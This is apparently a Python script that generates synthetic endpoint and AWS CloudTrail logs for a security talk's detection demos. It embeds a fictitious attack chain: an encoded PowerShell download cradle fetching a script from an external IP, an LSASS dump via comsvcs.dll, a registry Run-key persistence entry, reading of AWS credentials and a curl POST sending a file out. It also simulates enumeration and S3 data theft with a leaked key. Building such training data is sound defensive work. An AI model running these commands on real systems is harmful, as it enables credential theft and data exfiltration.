"""Gera os dados sintéticos das demos da palestra.

Saída (a partir da pasta deste script):
  endpoint/endpoint_*.json   200 mil eventos de processo (JSON lines), com uma
                             cadeia de ataque na estação WS-07 em 2026-12-03
  cloudtrail/AWSLogs/...     ~60 mil eventos de CloudTrail (.json.gz por hora),
                             com o uso da chave vazada a partir de 203.0.113.50

Uso:  python3 dados/gerar_dados.py
Determinístico (seed fixa): gera sempre os mesmos dados.
Tudo é fictício: hosts, usuários, chaves (AKIAEXAMPLE...) e IPs de documentação
(RFC 5737: 192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24).
"""
import json, random, gzip, os, base64
from datetime import datetime, timedelta, timezone

random.seed(7)
OUT = os.path.dirname(os.path.abspath(__file__))
os.makedirs(f"{OUT}/endpoint", exist_ok=True)

# ---------------- endpoint ----------------
hosts = [f"WS-{i:02d}" for i in range(1, 41)] + ["SRV-DC01", "SRV-FILE01", "SRV-WEB01"]
users = ["ana", "bruno", "carla", "diego", "elisa", "fabio", "gabi", "hugo", "iris", "joao"]
benign = [
    ("explorer.exe", "chrome.exe", '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --type=renderer', "Process Create"),
    ("explorer.exe", "outlook.exe", '"C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE"', "Process Create"),
    ("services.exe", "svchost.exe", "C:\\Windows\\system32\\svchost.exe -k netsvcs -p", "Process Create"),
    ("explorer.exe", "teams.exe", '"C:\\Users\\{u}\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe"', "Process Create"),
    ("svchost.exe", "taskhostw.exe", "taskhostw.exe Install $(Arg0)", "Process Create"),
    ("explorer.exe", "powershell.exe", "powershell.exe -File C:\\Scripts\\inventario.ps1", "Process Create"),
    ("services.exe", "MsMpEng.exe", '"C:\\ProgramData\\Microsoft\\Windows Defender\\platform\\MsMpEng.exe"', "Process Create"),
    ("explorer.exe", "excel.exe", '"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE" /dde', "Process Create"),
    ("chrome.exe", "chrome.exe", "chrome.exe --type=gpu-process --gpu-preferences=UAAAAAAAAADgAAAYAAAAAAAAAAAAAAAAAABgAAAAAAAwAAAAAAAAAA", "Process Create"),
    ("svchost.exe", "wuauclt.exe", "wuauclt.exe /UpdateDeploymentProvider UpdateDeploymentProvider.dll", "Process Create"),
    ("explorer.exe", "code.exe", '"C:\\Users\\{u}\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe"', "Process Create"),
    ("cmd.exe", "git.exe", "git pull origin main", "Process Create"),
]
start = datetime(2026, 12, 1, 0, 0, tzinfo=timezone.utc)
rows = []
for i in range(200_000):
    ts = start + timedelta(seconds=random.randint(0, 5 * 86400 - 1))
    p, img, cl, msg = random.choice(benign)
    u = random.choice(users)
    rows.append({"ts": ts.isoformat().replace("+00:00", "Z"), "host": random.choice(hosts), "user": u,
                 "event_id": 1, "parent_image": p, "image": img, "command_line": cl.replace("{u}", u),
                 "msg": msg})

payload = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/a.ps1')".encode("utf-16-le")).decode()
attack = [
    ("2026-12-03T09:12:41Z", "outlook.exe", "winword.exe", '"WINWORD.EXE" /n "C:\\Users\\ana\\Downloads\\fatura_dezembro.docm"', "Process Create", 1),
    ("2026-12-03T09:13:05Z", "winword.exe", "powershell.exe", f"powershell.exe -nop -w hidden -EncodedCommand {payload[:60]}", "Process Create", 1),
    ("2026-12-03T09:13:07Z", "powershell.exe", "powershell.exe", "Network connection to 198.51.100.23:80 (http) download a.ps1", "Network Connect", 3),
    ("2026-12-03T09:15:22Z", "powershell.exe", "rundll32.exe", "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 724 C:\\Users\\Public\\l.dmp full", "Process Create", 1),
    ("2026-12-03T09:15:22Z", "rundll32.exe", "lsass.exe", "Process access to lsass.exe GrantedAccess 0x1fffff", "Process Access", 10),
    ("2026-12-03T09:20:10Z", "powershell.exe", "reg.exe", 'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v OneDriveSync /d "C:\\Users\\Public\\sync.exe"', "Registry Set", 13),
    ("2026-12-03T09:31:48Z", "powershell.exe", "cmd.exe", "cmd.exe /c type C:\\Users\\ana\\.aws\\credentials", "Process Create", 1),
    ("2026-12-03T09:32:02Z", "cmd.exe", "curl.exe", "curl.exe -s -X POST --data-binary @C:\\Users\\Public\\c.txt http://198.51.100.23/up", "Process Create", 1),
]
for ts, p, img, cl, msg, eid in attack:
    rows.append({"ts": ts, "host": "WS-07", "user": "ana", "event_id": eid, "parent_image": p, "image": img,
                 "command_line": cl, "msg": msg})
random.shuffle(rows)
for part in range(4):
    with open(f"{OUT}/endpoint/endpoint_{part}.json", "w") as f:
        for r in rows[part::4]:
            f.write(json.dumps(r) + "\n")

# ---------------- cloudtrail ----------------
CT = f"{OUT}/cloudtrail"
keys = {f"AKIAEXAMPLE{n.upper():<5}".replace(" ", "X"): n for n in ["ana", "bruno", "carla", "deploy", "backup"]}
corp_ips = ["192.0.2.10", "192.0.2.11"]
normal_events = [("s3.amazonaws.com", "GetObject"), ("s3.amazonaws.com", "PutObject"), ("ec2.amazonaws.com", "DescribeInstances"),
                 ("sts.amazonaws.com", "AssumeRole"), ("logs.amazonaws.com", "PutLogEvents"), ("lambda.amazonaws.com", "Invoke"),
                 ("s3.amazonaws.com", "ListObjects"), ("kms.amazonaws.com", "Decrypt")]

def rec(t, key, ip, src, name, bucket=None, obj=None, ua="aws-cli/2.17.0"):
    r = {"eventVersion": "1.10", "eventTime": t.strftime("%Y-%m-%dT%H:%M:%SZ"), "eventSource": src, "eventName": name,
         "awsRegion": "sa-east-1", "sourceIPAddress": ip, "userAgent": ua,
         "userIdentity": {"type": "IAMUser", "userName": keys[key], "accessKeyId": key, "accountId": "111122223333"},
         "eventID": f"{random.getrandbits(64):016x}"}
    if bucket:
        r["requestParameters"] = {"bucketName": bucket, "key": obj or ""}
    return r

by_hour = {}
for i in range(60_000):
    t = start + timedelta(seconds=random.randint(0, 5 * 86400 - 1))
    k = random.choice(list(keys))
    src, name = random.choice(normal_events)
    r = rec(t, k, random.choice(corp_ips), src, name, *(("app-dados", f"rel/{i}.csv") if src.startswith("s3") else ()))
    by_hour.setdefault(t.strftime("%Y/%m/%d/%H"), []).append(r)

ana = "AKIAEXAMPLEANAXX"
att = "203.0.113.50"
t0 = datetime(2026, 12, 3, 9, 47, 12, tzinfo=timezone.utc)
seq = [rec(t0, ana, att, "sts.amazonaws.com", "GetCallerIdentity", ua="python-requests/2.32")]
enum = [("iam.amazonaws.com", "ListUsers"), ("iam.amazonaws.com", "ListRoles"), ("s3.amazonaws.com", "ListBuckets"),
        ("ec2.amazonaws.com", "DescribeInstances"), ("iam.amazonaws.com", "ListAttachedUserPolicies"),
        ("secretsmanager.amazonaws.com", "ListSecrets"), ("ec2.amazonaws.com", "DescribeSecurityGroups")]
for j in range(84):
    s, n = enum[j % len(enum)]
    seq.append(rec(t0 + timedelta(seconds=20 + j * 2), ana, att, s, n, ua="python-requests/2.32"))
tw = t0 + timedelta(minutes=4, seconds=10)
for b in ["app-dados", "financeiro-backup", "logs-prod"]:
    seq.append(rec(tw, ana, att, "s3.amazonaws.com", "PutObject", b, "check_7f3a.txt", ua="python-requests/2.32"))
    seq.append(rec(tw + timedelta(seconds=2), ana, att, "s3.amazonaws.com", "DeleteObject", b, "check_7f3a.txt", ua="python-requests/2.32"))
    tw += timedelta(seconds=7)
for j in range(40):
    seq.append(rec(tw + timedelta(seconds=10 + j), ana, att, "s3.amazonaws.com", "GetObject", "financeiro-backup",
                   f"2026/folha_{j:02d}.parquet", ua="python-requests/2.32"))
for r in seq:
    by_hour.setdefault(r["eventTime"][:13].replace("-", "/").replace("T", "/"), []).append(r)

for h, recs in by_hour.items():
    d = f"{CT}/AWSLogs/111122223333/CloudTrail/sa-east-1/{h[:10]}"
    os.makedirs(d, exist_ok=True)
    with gzip.open(f"{d}/111122223333_CloudTrail_sa-east-1_{h.replace('/', '')}.json.gz", "wt") as f:
        json.dump({"Records": recs}, f)
print(f"endpoint: {len(rows)} eventos | cloudtrail: {sum(len(v) for v in by_hour.values())} eventos")
